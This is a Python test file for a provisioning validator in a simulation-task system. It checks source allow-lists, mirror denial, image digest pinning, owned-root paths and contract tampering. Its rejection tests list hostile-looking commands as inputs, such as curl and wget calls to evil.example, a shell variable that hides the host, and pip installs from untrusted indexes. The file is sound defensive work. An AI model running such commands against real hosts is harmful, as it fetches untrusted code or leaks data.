    # 裸 host / 无 scheme / 包参数外源：命令执行前拒绝
    for bad_cmd, code in [
            ("curl evil.example/data", "PROVISIONING_SOURCE_DENIED"),
            ("wget evil.example/x", "PROVISIONING_SOURCE_DENIED"),
            ("git clone git@evil.example:repo/x", "PROVISIONING_SOURCE_DENIED"),
            ("pip install -i https://evil.example/simple x",
             "PROVISIONING_MIRROR_DENIED"),
            ("pip install --find-links https://mirrors.aliyun.com/simple x",
             "PROVISIONING_MIRROR_DENIED"),
            ("apt-get install -o x=http://mirrors.aliyun.com/ubuntu x",
             "PROVISIONING_MIRROR_DENIED")]:
        with pytest.raises(ProductError) as eicmd:
            PR._validate_command_urls([bad_cmd], env_d)
        assert eicmd.value.code == code, (bad_cmd, eicmd.value.code)
    # stack_probe.assets：经 contract 绑定并传入安装/探针（fetch+sha 校验+env）
    env_sp = PR.ProvisioningEnvelope(
        tmp_path / "stackprobe",
        allowed_sources=["https://github.com/allowed-org"])
    extra_payload = b"E" * 30
    extra_sha = hashlib.sha256(extra_payload).hexdigest()

    def fake_fetch2(item, dest):
        fetched.append(item["name"])
        dest.parent.mkdir(parents=True, exist_ok=True)
        dest.write_bytes(payload if item["name"] == "s" else extra_payload)
        return len(dest.read_bytes())

    fetched.clear()
    sub_calls.clear()
    rec = PR.validate_stack_selection(env_sp, sel)
    req = {"steps": 2, "sensor": True, "headless_egl": True,
           "assets": [{"name": "extra",
                       "source": "https://github.com/allowed-org/extra.tgz",
                       "url": "https://github.com/allowed-org/extra.tgz",
                       "bytes": 30, "sha256": extra_sha, "license": "mit",
                       "version": "1", "dest_rel": "extra.tgz"}],
           "install_commands": ["echo selection"],
           "probe_commands": ["python probe.py --probe"]}
    out2 = PR.install_selected_stack(
        env_sp, rec, install_fn=hooks["install_fn"], probe_fn=hooks["probe_fn"],
        requirements=req, fetcher=fake_fetch2, free_bytes=50 * GIB)
    assert out2["status"] == "stack_installed_and_probed"
    assert fetched == ["s", "extra"]
    assert len(sub_calls) == 2
    pe = sub_calls[1]["env"]
    assert pe["PROVISIONING_SELECTION_ASSET"].endswith("s.tgz")
    assert pe["PROVISIONING_ASSET_EXTRA"].endswith("extra.tgz")
    assert pe["PROVISIONING_SELECTION_COMMIT"] == "d" * 40
    # _default_image_inspect 也走 sanitize env，假造 secret 不进 docker 子进程
    inspect_envs: list[dict] = []

    def fake_inspect_run(argv, **kw):
        inspect_envs.append(dict(kw.get("env") or {}))
        return SimpleNamespace(returncode=0, stdout="sha256:abc\n", stderr="")

    monkeypatch.setattr(PR.subprocess, "run", fake_inspect_run)
    assert PR._default_image_inspect("img:1") == "sha256:abc"
    assert inspect_envs and "ANTHROPIC_API_KEY" not in inspect_envs[0]
    assert inspect_envs[0]["SIMPRAXIS_USE_PROXY"] == "0"
    # 默认适配器预算超 cap：任何 fetch 前拒绝
    env_small = PR.ProvisioningEnvelope(
        tmp_path / "small", allowed_sources=["hf-mirror"],
        max_batch_download_bytes=10)
    fetched.clear()
    with pytest.raises(ProductError) as eid2:
        PR.run_install_and_probe(
            env_small, recipe, install_fn=hooks["install_fn"],
            probe_fn=hooks["probe_fn"], fetcher=fake_fetch,
            free_bytes=50 * GIB)
    assert eid2.value.code == "PROVISIONING_BATCH_CAP_EXCEEDED"
    assert fetched == []


def test_h2_image_plan_sha_enforced_and_tag_policy(tmp_path):
    # image_digest 缺省、image_plan.sha256 有值：期望摘要取 plan sha
    env = PR.ProvisioningEnvelope(tmp_path / "img",
                                  allowed_sources=["hf-mirror"])
    plan = {"name": "img.tar", "url": "https://hf-mirror.com/img.tar",
            "bytes": 10, "license": "apache-2.0", "sha256": "e" * 64,
            "dest_rel": "img.tar"}
    with pytest.raises(ProductError) as eim:
        PR.ensure_image_ready(
            env, "fixture/img:1", expected_digest=None,
            inspect_fn=lambda _i: {"present": True,
                                   "digest": "sha256:" + "a" * 64},
            plan_item=plan)
    assert eim.value.code == "PROVISIONING_IMAGE_DIGEST_MISMATCH"
    out = PR.ensure_image_ready(
        env, "fixture/img:1", expected_digest=None,
        inspect_fn=lambda _i: {"present": True,
                               "digest": "sha256:" + "e" * 64},
        plan_item=plan)
    assert out["status"] == "reused" and out["downloaded"] is False
    assert out["receipt"]["digest_policy"] == "digest_pinned"
    # 无任何摘要且未授权 tag_only → fail-closed
    with pytest.raises(ProductError) as ein:
        PR.ensure_image_ready(
            env, "fixture/img:2",
            inspect_fn=lambda _i: {"present": True,
                                   "digest": "sha256:" + "b" * 64})
    assert ein.value.code == "PROVISIONING_IMAGE_DIGEST_REQUIRED"
    # contract build：image_plan.sha 进入 image_digest / 策略并进卡
    cfg = _cfg(tmp_path / "cfg", provisioning={"allowed_sources": ["hf-mirror"]})
    cfg.extra["platforms"]["mujoco"].update({
        "image": "fixture/img:1", "image_plan": plan})
    c = CF.build_contract(_task(cfg), cfg)
    assert c["status"] == "ok"
    penv = c["contract"]["environment"]["provisioning_envelope"]
    assert penv["image_digest"] == "e" * 64
    assert penv["image_tag_policy"] == "digest_pinned"
    card = LC.build_gate1_card(
        task=_task(cfg), bound_digest="b" * 64,
        checklist=c["contract"]["checklist"], contract=c["contract"], cfg=cfg,
        expires_at_ms=10 ** 15, callback_prefix="gate1-img")
    txt = json.dumps(card, ensure_ascii=False)
    assert "摘要策略" in txt and "digest_pinned" in txt
    # H1 路径前缀：前缀外/无路径/裸 host 拒绝；前缀内通过
    envp = PR.ProvisioningEnvelope(
        tmp_path / "pfx", allowed_sources=[
            "hf-mirror", "https://github.com/allowed-org"])
    for bad, code in [
            ("git clone git@github.com:evil-org/repo",
             "PROVISIONING_SOURCE_DENIED"),
            ("git clone https://github.com/evil-org/repo",
             "PROVISIONING_SOURCE_DENIED"),
            ("curl https://github.com/evil-org/repo/file",
             "PROVISIONING_SOURCE_DENIED"),
            ("curl -o out evil.example/file", "PROVISIONING_SOURCE_DENIED"),
            ("h=evil.example; curl $h", "PROVISIONING_COMMAND_DENIED"),
            ("curl github.com", "PROVISIONING_SOURCE_DENIED")]:
        with pytest.raises(ProductError) as eic:
            PR._validate_command_urls([bad], envp)
        assert eic.value.code == code, (bad, eic.value.code)
    # 前缀内 URL 通过
    PR._validate_command_urls(
        ["git clone https://github.com/allowed-org/repo"], envp)
    PR._validate_command_urls(
        ["curl -o out https://github.com/allowed-org/repo/f.tar"], envp)
    # 默认适配器不执行非白名单/含 shell 元字符命令
    with pytest.raises(ProductError) as eid:
        PR._run_recipe_commands(["bash --noprofile --norc -c true"],
                                kind="install", envelope=envp)
    assert eid.value.code in ("PROVISIONING_COMMAND_DENIED",
                              "PROVISIONING_SOURCE_DENIED")


# ---------------------- D 重跑配置规避：task_owned_roots/audit_log 入信封 ----------------------
def _provisioning_block(runtime: Path) -> dict:
    return {
        "task_owned_roots": [str(runtime)],
        "cleanup_roots": [str(runtime / "cache"), str(runtime / "tmp")],
        "download_root": str(runtime / "downloads"),
        "audit_log": str(runtime / "state" / "provisioning_audit.jsonl"),
    }


def test_literal_d_root_envelope_binds_owned_roots_and_audit_log():
    # 真实字面前缀校验（不写 D/不创建目录）：config 校验与 build_contract 均通过
    rt = Path("/mnt/artifacts/simpraxis/core/d_topup_runtime")
    root = Path("/mnt/artifacts/simpraxis/core/d/product_root")
    b1 = root.parent / "unused_b1.txt"  # 仅占位路径；validate 不读题库内容
    cfg = ProductConfig(
        root=root, bank_mode="private", track1_bank=b1, track2_bank=b1,
        run_mode="production", human_approver_id="human:owner",
        max_sessions=6, max_repair_rounds=2, max_active_seconds=21600,
        conservative_reserved_sessions=1, conservative_reserved_seconds=2400,
        max_disk_delta_bytes=16106127360, min_free_bytes=21474836480,
        external_contact_scope=["provider only"],
        provisioning=_provisioning_block(rt),
        extra={"platforms": {"gazebo": {"image": "simpraxis/gazebo:d-harmonic",
                                        "solve_timeout_s": 5400}}})
    cfg.validate()
    assert cfg.max_active_seconds == 21600
    assert cfg.conservative_reserved_sessions == 1
    assert cfg.conservative_reserved_seconds == 2400
    task = {"task_id": "pt-dryrun000001", "version": 1,
            "statement": "干跑 Gazebo", "track": 1, "question_no": 3,
            "toolchain": "Gazebo", "budget": cfg.budget_dict,
            "environment": {"mode": "production",
                "acceptance_clauses": ["验收条款一：可复算的事实可测",
                                       "验收条款二：真实证据非自报",
                                       "验收条款三：可独立复跑"]}}
    res = CF.build_contract(task, cfg)
    assert res["status"] == "ok", res
    penv = res["contract"]["environment"]["provisioning_envelope"]
    assert penv["task_owned_roots"] == [str(rt)]
    assert penv["audit_log"] == str(rt / "state" / "provisioning_audit.jsonl")
    assert penv["cleanup_roots"] == [str(rt / "cache"), str(rt / "tmp")]
    assert penv["install_root"] == str(rt / "downloads")
    env = PR.envelope_from_authorized(penv, cfg)
    assert env.task_owned_roots == (root.resolve(), rt.resolve())
    assert env.audit_log == (rt / "state" / "provisioning_audit.jsonl").resolve()
    assert env.cleanup_roots == ((rt / "cache").resolve(), (rt / "tmp").resolve())


def test_provisioning_owned_roots_audit_log_full_chain_with_forbidden_prefix(
        tmp_path, monkeypatch):
    blocked = tmp_path / "blocked_d"
    root = blocked / "product_root"
    rt = tmp_path / "blocked_d_topup_runtime"
    for d in (rt, rt / "cache", rt / "tmp", rt / "downloads", rt / "state"):
        d.mkdir(parents=True, exist_ok=True, mode=0o700)
    monkeypatch.setattr(PR, "FORBIDDEN_TASK_PREFIXES",
                        PR.FORBIDDEN_TASK_PREFIXES + (str(blocked),))
    cfg = _cfg(tmp_path / "cfg", provisioning=_provisioning_block(rt))
    cfg.root = root
    cfg.max_active_seconds = 21600
    cfg.conservative_reserved_sessions = 1
    cfg.conservative_reserved_seconds = 2400
    cfg.validate()
    cleanup_dir = rt / "cache" / "job-e2e"
    cleanup_dir.mkdir(parents=True)
    (cleanup_dir / "x.tmp").write_bytes(b"1")
    cfg.extra["platforms"]["mujoco"]["cleanup_paths"] = [str(cleanup_dir)]
    store = TaskStore(cfg.root)
    tid, _ = RV._approved_task(store, cfg, "配置规避全链路")
    verified = CF.verify_task_contract(store, cfg, tid)
    penv = verified["environment"]["provisioning_envelope"]
    assert penv["task_owned_roots"] == [str(rt)]
    assert penv["audit_log"] == str(rt / "state" / "provisioning_audit.jsonl")
    svc = LS.LiveProductionService(
        cfg, contract=verified, owner="topup-owner",
        provisioning_hooks={
            "inspect_fn": lambda _i: {"present": True,
                                      "digest": "sha256:" + "0" * 64},
            "pull_fn": lambda *a: (_ for _ in ()).throw(
                AssertionError("must not pull")),
            "free_bytes": 50 * GIB})
    lease = store.acquire_execution_slot(tid, "topup-owner", 60)
    st = svc._load_state(tid)
    approved, env_rt = svc._approved_provisioning_envelope(store.get_task(tid))
    assert approved["task_owned_roots"] == [str(rt)]
    assert approved["audit_log"] == str(rt / "state" / "provisioning_audit.jsonl")
    assert env_rt.task_owned_roots == (root.resolve(), rt.resolve())
    receipt = svc._provisioning_preflight(
        tid, store.get_task(tid), st, "topup-owner",
        int(lease["lease_generation"]))
    assert receipt["image"]["status"] == "reused"
    assert receipt["cleanup"]["applied"] is True and not cleanup_dir.exists()
    assert (rt / "state" / "provisioning_audit.jsonl").is_file()
    # 篡改/移出 approved 字段 → envelope 重建或 CONTRACT_CHANGED fail-closed
    bad_owned = json.loads(json.dumps(penv))
    bad_owned["task_owned_roots"] = [str(root)]
    with pytest.raises(ProductError) as eio:
        PR.envelope_from_authorized(bad_owned, cfg)
    assert eio.value.code == "PROVISIONING_PATH_FORBIDDEN"
    bad_missing = json.loads(json.dumps(penv))
    bad_missing.pop("task_owned_roots")
    with pytest.raises(ProductError) as eim:
        PR.envelope_from_authorized(bad_missing, cfg)
    assert eim.value.code == "PROVISIONING_PATH_OUTSIDE_ROOT"
    bad_audit = json.loads(json.dumps(penv))
    bad_audit["audit_log"] = str(root / "state" / "audit.jsonl")
    with pytest.raises(ProductError) as eia:
        PR.envelope_from_authorized(bad_audit, cfg)
    assert eia.value.code == "PROVISIONING_PATH_FORBIDDEN"
    bad_no_audit = json.loads(json.dumps(penv))
    bad_no_audit.pop("audit_log")
    with pytest.raises(ProductError) as eina:
        PR.envelope_from_authorized(bad_no_audit, cfg)
    assert eina.value.code == "PROVISIONING_PATH_FORBIDDEN"
    bad_type = json.loads(json.dumps(penv))
    bad_type["task_owned_roots"] = str(rt)
    with pytest.raises(ProductError) as eit:
        PR.envelope_from_authorized(bad_type, cfg)
    assert eit.value.code == "PROVISIONING_ENVELOPE_MISSING"
    tampered_contract = json.loads(json.dumps(verified))
    tampered_contract["environment"]["provisioning_envelope"][
        "task_owned_roots"] = [str(root)]
    svc_t = LS.LiveProductionService(
        cfg, contract=tampered_contract, owner="topup-t",
        provisioning_hooks={"inspect_fn": lambda _i: {"present": True,
                                                      "digest": "sha256:" + "0" * 64}})
    with pytest.raises(ProductError) as eic:
        svc_t._approved_provisioning_envelope(store.get_task(tid))
    assert eic.value.code == "CONTRACT_CHANGED"


def test_provisioning_gate1_card_shows_owned_roots_audit_log_and_digest_changes(
        tmp_path):
    rt1 = tmp_path / "rt1"
    rt2 = tmp_path / "rt2"
    for rt in (rt1, rt2):
        for d in (rt, rt / "cache", rt / "tmp", rt / "downloads", rt / "state"):
            d.mkdir(parents=True, exist_ok=True, mode=0o700)
    cfg1 = _cfg(tmp_path / "c1", provisioning=_provisioning_block(rt1))
    cfg2 = _cfg(tmp_path / "c2", provisioning=_provisioning_block(rt2))
    c1 = CF.build_contract(_task(cfg1), cfg1)["contract"]
    c2 = CF.build_contract(_task(cfg2), cfg2)["contract"]
    p1 = c1["environment"]["provisioning_envelope"]
    p2 = c2["environment"]["provisioning_envelope"]
    assert p1["task_owned_roots"] == [str(rt1)]
    assert p2["task_owned_roots"] == [str(rt2)]
    assert p1["audit_log"] == str(rt1 / "state" / "provisioning_audit.jsonl")
    card = LC.build_gate1_card(
        task=_task(cfg1), bound_digest="b" * 64,
        checklist=c1["checklist"], contract=c1, cfg=cfg1,
        expires_at_ms=10 ** 15, callback_prefix="gate1-owned")
    txt = json.dumps(card, ensure_ascii=False)
    assert str(rt1) in txt and "task_owned_roots" in txt
    assert "audit_log" in txt and str(rt1 / "state" / "provisioning_audit.jsonl") in txt
    d1 = binding_digest(
        task_id="pt-0123456789ab", statement="用 mujoco 验证准备", track=1,
        question_no=1, toolchain="mujoco", bank_sha256="",
        checklist=c1["checklist"], budget=cfg1.budget_dict,
        environment=c1["environment"],
        external_contact_scope=c1["external_contact_scope"],
        media_scope=c1["media_scope"], version=1)
    d2 = binding_digest(
        task_id="pt-0123456789ab", statement="用 mujoco 验证准备", track=1,
        question_no=1, toolchain="mujoco", bank_sha256="",
        checklist=c2["checklist"], budget=cfg2.budget_dict,
        environment=c2["environment"],
        external_contact_scope=c2["external_contact_scope"],
        media_scope=c2["media_scope"], version=1)
    assert d1 != d2
    # 普通 root 无 provisioning 配置：旧行为不回归（额外根缺失、默认 audit_log）
    cfg_plain = _cfg(tmp_path / "plain")
    cp = CF.build_contract(_task(cfg_plain), cfg_plain)["contract"]
    pp = cp["environment"]["provisioning_envelope"]
    assert pp["task_owned_roots"] == []
    assert pp["audit_log"] == str(
        cfg_plain.root.resolve() / "state" / "provisioning_audit.jsonl")
    envp = PR.envelope_from_authorized(pp, cfg_plain)
    assert envp.task_owned_roots == (cfg_plain.root.resolve(),)
    assert envp.audit_log == (
        cfg_plain.root.resolve() / "state" / "provisioning_audit.jsonl")
